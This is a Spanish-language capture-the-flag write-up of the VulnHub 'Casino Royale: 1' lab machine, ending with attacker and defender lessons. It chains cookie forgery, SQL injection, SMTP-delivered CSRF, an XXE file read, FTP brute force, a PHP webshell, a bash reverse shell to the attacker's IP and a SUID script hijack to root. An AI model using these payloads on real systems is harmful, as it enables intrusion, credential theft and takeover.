# Casino Royale: 1 — VulnHub

<img src="../../img/writeups/vulnhub-casino-royale.svg" width="100%" alt="Casino Royale: 1">

**Dificultad:** Intermediate | **SO:** Linux (Debian) | **Fecha:** 2026-11-30 | **Autor:** krinoxx | **Plataforma:** [VulnHub (creosote)](https://www.vulnhub.com/entry/casino-royale-1,287/)

Máquina temática de James Bond en la que encadenamos un fallo de cookies inseguras, una inyección SQL a ciegas, un pivote de dominio virtual, un **CSRF disparado por ingeniería social vía SMTP**, una **inyección XXE**, fuerza bruta a FTP y, finalmente, una escalada de privilegios a través de un binario SUID que carga un script por ruta relativa.

---

## Índice

- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
  - [PokerMax Poker League y cookies inseguras](#pokermax-poker-league-y-cookies-inseguras)
  - [Inyección SQL en el login](#inyección-sql-en-el-login)
- [Acceso inicial](#acceso-inicial)
  - [Pivote al dominio y CSRF por SMTP en Snowfox CMS](#pivote-al-dominio-y-csrf-por-smtp-en-snowfox-cms)
  - [XXE, FTP y webshell](#xxe-ftp-y-webshell)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Arranco con descubrimiento de hosts en la red local para localizar la máquina. El objetivo es `192.168.1.81` (VMware), y mi equipo atacante es `192.168.1.172`.

```bash
arp-scan -I ens33 --localnet --ignoredups
```

#### Captura 01 — Descubrimiento de hosts con arp-scan

<img src="capturas/01.png" width="100%">

Escaneo completo de puertos TCP para no dejarme nada fuera del top-1000:

```bash
nmap -p- --open -sT --min-rate 5000 -vvv -n -Pn 192.168.1.81
```

#### Captura 02 — Escaneo de los 65535 puertos TCP

<img src="capturas/02.png" width="100%">

Cuatro puertos abiertos: **21 (FTP)**, **25 (SMTP)**, **80 (HTTP)** y **8081 (HTTP alternativo)**. Lanzo scripts por defecto y detección de versiones sobre ellos:

```bash
nmap -sC -sV -p21,25,80,8081 192.168.1.81 -oN targeted
```

#### Captura 03 — Detección de versiones y scripts por defecto

<img src="capturas/03.png" width="100%">

Datos clave de esta fase:

- **21/tcp** → `vsftpd 2.0.8 or later`.
- **25/tcp** → `Postfix smtpd`; el banner y el certificado TLS mencionan el nombre `casino` / `casino.localdomain`.
- **80/tcp** → `Apache 2.4.25 (Debian)`, con `robots.txt` que delata dos entradas *Disallowed*: `/cards` y `/kboard`.
- **8081/tcp** → servidor `PHP cli` (más adelante resulta ser `collect.php`, con el mensaje *"Collection Application put on hold due to lack of funds"* — un callejón sin salida).

Enumero rutas web conocidas con `http-enum`:

```bash
nmap --script http-enum -p80,8081 192.168.1.81 -oN webScan
```

#### Captura 04 — Enumeración de directorios con http-enum

<img src="capturas/04.png" width="100%">

Aparecen `/phpmyadmin/`, `/cards/`, `/includes/` y, lo más interesante, `/install/`. Las rutas `/cards` y `/kboard` solo contienen imágenes de la película (señuelos), y phpMyAdmin rechaza `root@localhost`, así que el foco pasa a `/install/`.

---

## Enumeración web

### PokerMax Poker League y cookies inseguras

El `robots.txt` confirma las rutas que el administrador quería ocultar:

#### Captura 05 — robots.txt

<img src="capturas/05.png" width="100%">

La ruta `/install/` identifica el software y su versión: **PokerMax Pro Poker League v0.13** (de SteveDawson.com).

#### Captura 06 — Instalador de PokerMax Poker League v0.13

<img src="capturas/06.png" width="100%">

Con nombre y versión, busco exploits conocidos:

```bash
searchsploit pokermax
```

#### Captura 07 — searchsploit identifica el fallo

<img src="capturas/07.png" width="100%">

El exploit `php/webapps/6766.txt` describe un **manejo inseguro de cookies**: basta con fijar la cookie `ValidUserAdmin=admin` en el navegador y visitar `/pokeradmin/configure.php` para quedar autenticado como administrador.

#### Captura 08 — PoC de "Insecure Cookie Handling"

<img src="capturas/08.png" width="100%">

Aplico el truco desde la consola del navegador en el panel de login:

```javascript
document.cookie = "ValidUserAdmin=admin";
```

#### Captura 09 — Inyección de la cookie desde la consola

<img src="capturas/09.png" width="100%">

Al recargar `/pokeradmin/configure.php` entro en el panel de configuración, que me regala dos piezas de oro: las credenciales del panel (`admin` / `raise12million`) y, en la *League Information*, el **dominio virtual `casino-royale.local`**.

#### Captura 10 — Panel configure.php: credenciales y dominio

<img src="capturas/10.png" width="100%">

### Inyección SQL en el login

El propio formulario de login (`/pokeradmin/index.php`) es vulnerable a SQLi en el campo `username`. Interceptando con Burp confirmo el bypass de autenticación:

```
op=adminlogin&username=admin' or 1=1-- -&password=admin
```

#### Captura 11 — Bypass de autenticación con `or 1=1`

<img src="capturas/11.png" width="100%">

Enumero el número de columnas con `order by` (rompe en 8 → **7 columnas**) y lo confirmo con un `UNION`:

```
op=adminlogin&username=admin' union select 1,2,3,4,5,6,7-- -&password=admin
```

#### Captura 12 — UNION con 7 columnas

<img src="capturas/12.png" width="100%">

Como la respuesta no refleja directamente el contenido de las columnas, cambio a **inyección a ciegas basada en tiempo** (blind time-based), midiendo el retraso de `sleep()`:

```
op=adminlogin&username=admin' and if(substr(database(),1,1)='p',sleep(5),1)-- -&password=admin
```

#### Captura 13 — Prueba de concepto blind time-based

<img src="capturas/13.png" width="100%">

Automatizo la extracción carácter a carácter con un script en Python (pwntools), usando un umbral de `0.85 s` para decidir si el carácter es correcto:

#### Captura 14 — Script de extracción blind (sqli.py)

<img src="capturas/14.png" width="100%">

Con el mismo script voy iterando la consulta para sacar `database()` (→ `pokerleague`), los esquemas, las tablas y las credenciales. El volcado de esquemas revela uno llamado **`vip`**, que apunta a una segunda aplicación:

#### Captura 15 — Esquemas de la base de datos (aparece `vip`)

<img src="capturas/15.png" width="100%">

Y de la tabla `pokermax_admin` extraigo las credenciales, que confirman las ya vistas en `configure.php`:

#### Captura 16 — Credenciales volcadas: admin:raise12million

<img src="capturas/16.png" width="100%">

> Tablas de `pokerleague`: `pokermax_admin`, `pokermax_players`, `pokermax_scores`, `pokermax_tournaments`. La SQLi no aporta credenciales nuevas (ya teníamos `raise12million`), pero confirma la vía y descubre el esquema `vip`.

---

## Acceso inicial

### Pivote al dominio y CSRF por SMTP en Snowfox CMS

Dentro del panel de PokerMax, la ficha de un jugador (`player-manage_.php`, usuario *Valenka*) deja la instrucción explícita de usar el dominio virtual y una ruta nueva: `/vip-client-portfolios/?uri=blog` y *"We are casino-royale.local -- Update your hosts file!"*.

#### Captura 17 — Pista del dominio virtual en el panel

<img src="capturas/17.png" width="100%">

Añado la entrada a mi fichero de hosts y accedo al nuevo sitio, que resulta ser **Snowfox CMS** servido en `/vip-client-portfolios/?uri=...`:

```bash
echo "192.168.1.81  casino-royale.local" | sudo tee -a /etc/hosts
```

Busco exploits para Snowfox:

```bash
searchsploit snowfox
```

#### Captura 18 — searchsploit: CSRF (Add Admin) en Snowfox CMS

<img src="capturas/18.png" width="100%">

El exploit `php/webapps/35301.html` es un **CSRF que crea un usuario administrador**. Adapto el PoC a este objetivo (`pwned.html`), creando el usuario `Krinoxx:krinoxx123` en el grupo *Administrators* (userGroup 34) y *All Users* (33):

#### Captura 19 — Formulario CSRF adaptado (pwned.html)

<img src="capturas/19.png" width="100%">

El CSRF necesita que una sesión administrativa cargue el formulario. El puerto 25 (SMTP) acepta correo sin autenticación y hay un **proceso automático (Valenka) que abre los enlaces** recibidos — lo validé antes con un `test.html` que generó una petición de vuelta a mi servidor. Sirvo el `pwned.html` y le envío el enlace por SMTP:

```bash
sudo python3 -m http.server 80
telnet 192.168.1.81 25
```

#### Captura 20 — Entrega del enlace malicioso por SMTP

<img src="capturas/20.png" width="100%">

La víctima abre el enlace y dispara el CSRF con su sesión de administrador, como confirma el `GET /pwned.html 200` en mi servidor:

#### Captura 21 — La víctima ejecuta el CSRF (callback 200)

<img src="capturas/21.png" width="100%">

Ya puedo iniciar sesión en Snowfox con el admin recién creado:

#### Captura 22 — Login en Snowfox como krinoxx

<img src="capturas/22.png" width="100%">

Como administrador, reviso las cuentas (`bond`, `le`, `valenka`...). La ficha del usuario **`le`** (id 7) contiene un *memo* revelador que apunta a una ruta oculta: `/ultra-access-view/main.php`.

#### Captura 23 — El memo de `le` revela /ultra-access-view/main.php

<img src="capturas/23.png" width="100%">

### XXE, FTP y webshell

La ruta `/ultra-access-view/main.php` acepta peticiones POST en crudo. Su código fuente, dejado en un comentario HTML, muestra que parsea XML del cuerpo de la petición con `LIBXML_NOENT | LIBXML_DTDLOAD` y `libxml_disable_entity_loader(false)` — una **inyección XXE** de manual:

#### Captura 24 — Código PHP (comentado) con parseo XML inseguro

<img src="capturas/24.png" width="100%">

El código refleja el valor de `<customer>` en *"Welcome ... !"*, el canal perfecto para exfiltrar datos. Monto un payload que declara una entidad externa apuntando a `/etc/passwd`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<creds>
  <customer>&xxe;</customer>
  <password>krinoxx123</password>
</creds>
```

#### Captura 25 — XXE exfiltrando /etc/passwd

<img src="capturas/25.png" width="100%">

El volcado revela al usuario **`ftpUserULTRA`** (uid 1002, home en `/var/www/html/ultra-access-view`). El propio comentario del `main.php` avisaba de que la contraseña del FTP *"is easy"*, así que lanzo fuerza bruta:

```bash
hydra -l ftpUserULTRA -P dictionary.txt ftp://192.168.1.81 -t 20
```

#### Captura 26 — hydra encuentra la contraseña FTP: bankbank

<img src="capturas/26.png" width="100%">

El FTP (`ftpUserULTRA:bankbank`) cae directamente en el **directorio web** `/ultra-access-view`, lo que me permite subir código que luego se ejecuta por HTTP:

#### Captura 27 — Login FTP sobre el directorio web

<img src="capturas/27.png" width="100%">

Preparo una webshell mínima:

```php
<?php system($_GET['cmd']); ?>
```

#### Captura 28 — Webshell cmd.php

<img src="capturas/28.png" width="100%">

Subir `cmd.php` directamente da `550 Permission denied` (filtro por extensión). Lo esquivo subiendo el fichero **sin extensión** y renombrándolo después a `.php3`, que Apache también interpreta como PHP:

#### Captura 29 — El filtro bloquea .php (550)

<img src="capturas/29.png" width="100%">

#### Captura 30 — Bypass: renombrar a cmd.php3

<img src="capturas/30.png" width="100%">

Tras un `chmod 777`, la webshell responde. Confirmo ejecución de comandos como `www-data`:

```
http://casino-royale.local/ultra-access-view/cmd.php3?cmd=whoami
```

#### Captura 31 — RCE confirmado como www-data

<img src="capturas/31.png" width="100%">

Escalo a una reverse shell completa:

```
cmd.php3?cmd=bash -c "bash -i >& /dev/tcp/192.168.1.172/443 0>&1"
```

#### Captura 32 — Petición de la reverse shell

<img src="capturas/32.png" width="100%">

#### Captura 33 — Shell recibida en el listener

<img src="capturas/33.png" width="100%">

Y la estabilizo (tratamiento de TTY) para poder trabajar con comodidad:

```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
```

#### Captura 34 — Tratamiento de la TTY

<img src="capturas/34.png" width="100%">

---

## Escalada de privilegios

Como `www-data`, busco ficheros de configuración en el árbol web:

```bash
find -name \*config\* 2>/dev/null -exec cat {} \; | less -r
```

#### Captura 35 — Config de Snowfox con credenciales de BD

<img src="capturas/35.png" width="100%">

El fichero expone `dbUser = valenka` y `dbPass = 11archives11!`. Pruebo **reutilización de contraseña** contra el usuario del sistema y funciona:

```bash
su valenka    # 11archives11!
```

#### Captura 36 — Reutilización de contraseña: su valenka

<img src="capturas/36.png" width="100%">

Ya como `valenka`, busco binarios SUID:

```bash
find / -perm -4000 2>/dev/null
```

#### Captura 37 — Binario SUID personalizado mi6_detect_test

<img src="capturas/37.png" width="100%">

Destaca `/opt/casino-royale/mi6_detect_test`, un binario SUID **propio** de la máquina. Al ejecutarlo desde `/tmp` tras crear un `run.sh` vacío, se comprueba que **carga `run.sh` por ruta relativa** (desde el directorio de trabajo actual), lo que permite secuestrar su ejecución:

#### Captura 38 — El binario carga run.sh desde el CWD

<img src="capturas/38.png" width="100%">

Escribo un `run.sh` malicioso que lance una shell con privilegios preservados:

```bash
#!/bin/bash
bash -p
```

#### Captura 39 — run.sh malicioso (bash -p)

<img src="capturas/39.png" width="100%">

Al ejecutar el binario SUID desde `/tmp`, este corre mi `run.sh` como root y `bash -p` me entrega la shell de **root**:

#### Captura 40 — ¡root!

<img src="capturas/40.png" width="100%">

Para rematar, sirvo la bandera que guarda root en `/root/flag` levantando un servidor PHP:

```bash
cd /root/flag
php -S 0.0.0.0:8084
```

#### Captura 41 — Sirviendo la flag desde /root/flag

<img src="capturas/41.png" width="100%">

#### Captura 42 — FLAG: CAPTURED

<img src="capturas/42.png" width="100%">

Máquina completada: de recon a **root** encadenando cookies inseguras → SQLi → pivote de dominio → CSRF por SMTP → XXE → brute force FTP → webshell → reutilización de credenciales → SUID con ruta relativa.

---

## Lecciones aprendidas

### Desde el punto de vista del atacante

- **Leer todo lo que la app te cuenta.** Los mensajes "de ambientación" (la *League Information*, el perfil del jugador, el memo de `le`, los comentarios del `main.php`) eran literalmente el mapa de la máquina: dominio virtual, rutas ocultas y pista del FTP débil.
- **Una vulnerabilidad puede ser solo el peldaño para la siguiente.** La cookie insegura ya daba acceso al panel y a `raise12million`; la SQLi reforzó el hallazgo y descubrió el esquema `vip`, que conectaba con Snowfox.
- **La ingeniería social necesita un disparador.** El CSRF de Snowfox es inútil sin una sesión admin que lo cargue; el SMTP abierto + un proceso que abre enlaces fue el vector. Conviene validar primero con un PoC inofensivo (`test.html`) antes de disparar el payload real.
- **Los filtros por extensión se saltan con extensiones alternativas.** `.php` bloqueado no significa que `.php3`/`.phtml` lo estén; subir sin extensión y renombrar por FTP fue suficiente.
- **Reutilización de credenciales.** La contraseña de la BD (`11archives11!`) era también la del usuario del sistema `valenka`: siempre probar las credenciales encontradas contra `su`/SSH.
- **Binarios SUID propios = sospechosos.** Un binario fuera de la lista estándar que invoca un script por ruta relativa es un hijack inmediato.

### Desde el punto de vista del defensor

- **No confiar en cookies de cliente para autenticación.** `ValidUserAdmin=admin` es un fallo de diseño; la autorización debe validarse en servidor contra la sesión.
- **Consultas parametrizadas.** La SQLi del login se evita con *prepared statements*; nunca concatenar entrada de usuario en SQL.
- **Deshabilitar entidades externas en el parser XML.** Mantener `libxml_disable_entity_loader(true)` y no usar `LIBXML_NOENT | LIBXML_DTDLOAD` neutraliza el XXE.
- **Protección anti-CSRF.** Tokens CSRF por formulario y validación de `Origin`/`Referer` habrían bloqueado la creación de admin.
- **Endurecer servicios de red.** SMTP no debería retransmitir ni permitir que automatismos abran enlaces arbitrarios; FTP con contraseñas triviales y escritura sobre el *webroot* es una combinación letal.
- **Subida de ficheros con lista blanca.** Validar por contenido y lista blanca de extensiones, y servir el directorio de subidas sin ejecución de código.
- **Revisar SUID y evitar rutas relativas.** Un binario SUID jamás debe ejecutar programas por nombre relativo ni heredar el `PATH`/CWD del usuario; usar rutas absolutas y soltar privilegios.
- **No reutilizar contraseñas** entre la base de datos y las cuentas del sistema, y no dejar credenciales en claro en ficheros de configuración legibles por `www-data`.

---

*Writeup educativo en entorno controlado.*
